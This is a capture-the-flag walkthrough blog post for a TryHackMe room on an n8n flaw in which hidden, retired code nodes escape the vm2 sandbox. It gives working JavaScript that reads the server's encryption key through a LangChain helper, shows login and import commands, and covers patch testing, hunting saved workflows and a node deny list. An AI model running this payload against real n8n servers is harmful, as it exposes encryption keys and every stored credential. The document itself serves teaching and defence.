---
title: "TryHackMe n8n CVE-2026-119408: Hidden Node Sandbox Escape"
date: 2026-12-29T10:01:00+05:30
lastmod: 2026-12-29T10:01:00+05:30
author: Animesh Roy
avatar: /img/avatar.jpeg
authorlink: https://anir0y.in
featureimage: img/thm-n8n-deprecated/00-thumbnail.png

categories:
  - TryHackMe
tags:
  - tryhackme
  - thm
  - rooms
  - n8n
  - CVE-2026-119408
  - Sandbox Escape
  - vm2
  - LangChain
  - Node.js
  - Workflow Automation
  - Recent Threats
  - Web Application Security

draft: false
description: "TryHackMe n8n CVE-2026-119408 walkthrough: a hidden, retired node still runs, escapes the vm2 sandbox and leaks the encryption key. Test it, then patch."
---

| <script src="https://tryhackme.com/badge/434937"></script>| <a class="twitter-follow-button" href="https://twitter.com/anir0y" data-size="large"> Follow @anir0y<a>|
|---|---|
|n8n: CVE-2026-119408 |![n8n CVE-2026-119408 room icon](https://cdn-images.tryhackme.com/room-icons/5f04259cf9bf5b57aed2c476-1794579992985)|

**n8n: CVE-2026-119408** is a Medium room in the Recent Threats module. n8n is a workflow automation tool, and it retired three old code nodes by hiding them from the editor's menu. The server kept running them. Any member who can import a workflow can name a hidden node in the file and run JavaScript inside the main server process. In this room you use one to read the server's encryption key, then watch the patched release refuse the same file.

If you want an easier start with the same product, try [n8n CVE-2025-68613](/post/thm-room-n8ncve202568613/), where an expression leads to command execution. For another sandbox that gave way, see [NoScope](/post/thm-room-noscoperce/).

The lab has two n8n servers: production on 2.42.5 (vulnerable) and staging on 2.42.6 (patched). I ran everything from the AttackBox.

## Task 1: What went wrong

Normal workflow code runs in a task runner, a separate process that keeps user code away from the server. The retired nodes never moved there. [Abraxas Labs](https://abraxaslabs.tech/research/n8n-function-vm2) showed the Function node running under the same process ID as the server itself. [The advisory](https://github.com/n8n-io/n8n/security/advisories/GHSA-9p7v-45m2-wxgj) lists three of them:

| Node | Type string |
|---|---|
| Function | `n8n-nodes-base.function` |
| Function Item | `n8n-nodes-base.functionItem` |
| LangChain Code | `@n8n/n8n-nodes-langchain.code` |

This task needs no answer. Start both machines and mark it complete.

## Task 2: Hidden is not blocked

The CVSS vector is `CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N`. The part that describes the attacker's account is **PR:L**, low privileges. An ordinary member login is enough, and `UI:N` means nobody has to click anything.

The Code node replaced the old ones on 14 October 2022. The check that makes the server refuse them was only merged on 8 October 2026, so the gap is roughly **4** years.

## Task 3: Log in as an ordinary member

Map the three lab names to your target first:

```bash
echo "MACHINE_IP automation.copperline.thm automation-staging.copperline.thm automation-files.copperline.thm" | sudo tee -a /etc/hosts
```

Sign in at `http://automation.copperline.thm:5678` with the account from the task and watch the Network tab. The form posts to **/rest/login**. The response also gives the account's role, `global:member`, so there is no admin access anywhere in this chain.

One trap: a made-up path under `/rest` returns a real 404, but a made-up path outside it returns the editor page with a 200. On this app a 200 alone does not prove that something exists.

## Task 4: Import a node the menu cannot find

Download the team's starter workflow and read the second node:

```bash
curl -s -o automation-starter.json http://automation-files.copperline.thm:8080/automation-starter.json
jq '.nodes[1] | {type, parameters}' automation-starter.json
```

```json
{
  "type": "@n8n/n8n-nodes-langchain.code",
  "parameters": {
    "code": {
      "execute": {
        "code": "return [{ json: { heartbeat: 'copperline-ok', ts: new Date().toISOString() } }];"
      }
    },
    "outputs": {
      "output": [
        {
          "type": "main"
        }
      ]
    }
  }
}
```

The code sits at **parameters.code.execute.code**. Import the file from the workflow menu (**Import**, then **From file**) and the hidden node lands on the canvas with no warning. Search for it in the nodes panel and n8n says it has no such thing:

![n8n editor with the Heartbeat node on the canvas while the nodes panel shows no results for langchain code](/img/thm-n8n-deprecated/01-node-missing-from-panel.png)

My nodes are connected because I saved the JSON through the API. A file import drops the connection, so select the Heartbeat node and use **Execute step** instead of running the whole workflow.

The room then has you break the file one change at a time. The server saved every version without complaint. Only the run failed:

| Change | Result when run |
|---|---|
| None | Returns `copperline-ok` and a timestamp |
| Code moved to a flat `jsCode` field | `No code for "Execute" set on node "Heartbeat` |
| `outputs` deleted | `The code doesn't return an array of arrays` |
| `outputs` moved outside `parameters` | Same error, so the misplaced key is ignored |

An array of arrays is **2** levels deep.

## Task 5: Escape the sandbox without a sandbox bug

The hidden node wraps your code in vm2, a library that gives it a fake, empty environment. The task text covers vm2's history: the maintainers gave up on it in 2023 and picked it up again in **2025**.

The escape follows [0x4bd0's write-up](https://0x4bd0.gitbook.io/4bd0_m4g3d/writeups/escaping-the-sandbox-n8n-langchain-code-node-vm2-escape-encryption-key-exfiltration) and needs no flaw in vm2 at all. The node is allowed to load LangChain packages, and one of them has a helper that reads environment variables. n8n loaded that package before the sandbox existed, so the helper still sees the real environment. Test it on something harmless first:

```javascript
const { getEnvironmentVariable } = require("@langchain/core/utils/env");

const containerTz = getEnvironmentVariable("GENERIC_TIMEZONE");

return [{ json: { container_timezone: containerTz } }];
```

![Heartbeat node running the timezone probe with container_timezone UTC in the output table](/img/thm-n8n-deprecated/02-timezone-escape.png)

The value is **UTC**. A name that is not set simply disappears from the output.

{{< ad >}}

To see how narrow the hole is, I ran the same four checks in three node types:

![Comparison of the hidden LangChain node, the hidden Function node and the modern Code node, where only the LangChain node returns UTC](/img/thm-n8n-deprecated/04-controls.png)

The direct routes are closed: `process.env` is empty or missing, `$env` is denied and `child_process` will not load. Only the hidden LangChain node gets the real value, through a LangChain package it is allowed to import. The Function node cannot use this trick because it cannot load that package. It still runs your code in the main process, so it is not safe either.

## Task 6: Read the key, then test the patch

Point the same helper at the encryption key and at the canary the team planted:

```javascript
const { getEnvironmentVariable } = require("@langchain/core/utils/env");

const key = getEnvironmentVariable("N8N_ENCRYPTION_KEY");
const canary = getEnvironmentVariable("COPPERLINE_FLAG");

return [{ json: { n8n_encryption_key: key, copperline_canary: canary } }];
```

![Heartbeat node output with the encryption key redacted and the copperline_canary flag visible](/img/thm-n8n-deprecated/03-key-and-canary.png)

The canary is **THM{fbc32cf3bf9f6889cb5b425a4d9c039e}**. I redacted the key.

What the key protects is n8n's stored **credentials**. On its own it opens nothing, but with a copy of the database it decrypts every saved login and API token. If this happened on a real server, upgrading would not be enough. You would also have to treat every stored credential as leaked and replace it.

### The patched server says no

Now send the untouched starter file to staging:

```bash
curl -s -c twin-jar.txt -o /dev/null -X POST -H "Content-Type: application/json" \
  -d '{"emailOrLdapLoginId":"member@n8nlab.thm","password":"Copperline2026"}' \
  http://automation-staging.copperline.thm:5679/rest/login
curl -s -b twin-jar.txt -o refusal-body.json -w "%{http_code}\n" -X POST \
  -H "Content-Type: application/json" \
  -d @automation-starter.json http://automation-staging.copperline.thm:5679/rest/workflows
jq . refusal-body.json
```

![Terminal showing the staging server answering 400 with a violations array whose first kind is added](/img/thm-n8n-deprecated/05-staging-400.png)

The status is **400**, and the first violation's kind is **added**, because the node is new to that workflow. I also tried the other two retired types, and both got the same answer. An ordinary Code node saved with a 200, so the server is refusing the node type and not the account or the file format.

The editor shows the same refusal:

![Problem saving workflow message in the staging editor saying the node type is deprecated](/img/thm-n8n-deprecated/06-staging-refusal.png)

**Help**, then **About n8n**, confirms that staging runs **2.42.6**:

![About n8n dialog on the staging server showing version 2.42.6](/img/thm-n8n-deprecated/07-staging-version.png)

## Task 7: Find what is already saved

The patch checks saves, not history. The advisory says it directly: "workflows already saved with these nodes continue to run unchanged". A malicious workflow planted before the upgrade keeps working after it, so you have to go looking. Export each workflow and count the three type strings:

```bash
grep -c '@n8n/n8n-nodes-langchain.code' heartbeat-carrier.json
  # 1, this workflow holds a LangChain Code node
grep -cE 'n8n-nodes-base\.function(Item)?' heartbeat-carrier.json
  # 0, no Function or Function Item node
```

A hit is not proof of an attack, because old legitimate workflows use these nodes too. Open each one and read the code.

The fixed releases are 2.42.6, 2.43.3 and 3.0.1. If you cannot upgrade yet, the advisory suggests blocking the nodes with `NODES_EXCLUDE` and limiting who can edit workflows, and it warns that neither is a full fix. Setting `NODES_EXCLUDE` replaces the default list, so keep the two default entries:

```bash
  # built from the documentation, not tested in this lab
NODES_EXCLUDE='["n8n-nodes-base.executeCommand","n8n-nodes-base.localFileTrigger","n8n-nodes-base.function","n8n-nodes-base.functionItem","@n8n/n8n-nodes-langchain.code"]'
```

Watch for `N8N_DEPRECATED_NODES_BLOCK=false` as well. It switches the new check off and brings the hole back. This task needs no answer.

## What to take away

1. **Hiding a feature does not remove it.** The menu had no trace of the node, and the server ran it anyway. When you test or retire something, check what the API accepts, not what the interface shows.
2. **A sandbox is only as strong as what it lets in.** vm2 did its job here. One allowed package, loaded before the sandbox started, was enough to read the real environment. Ask what the code inside can import, and where that code was loaded.

Room solved 100%: 7 tasks, 14 answers.
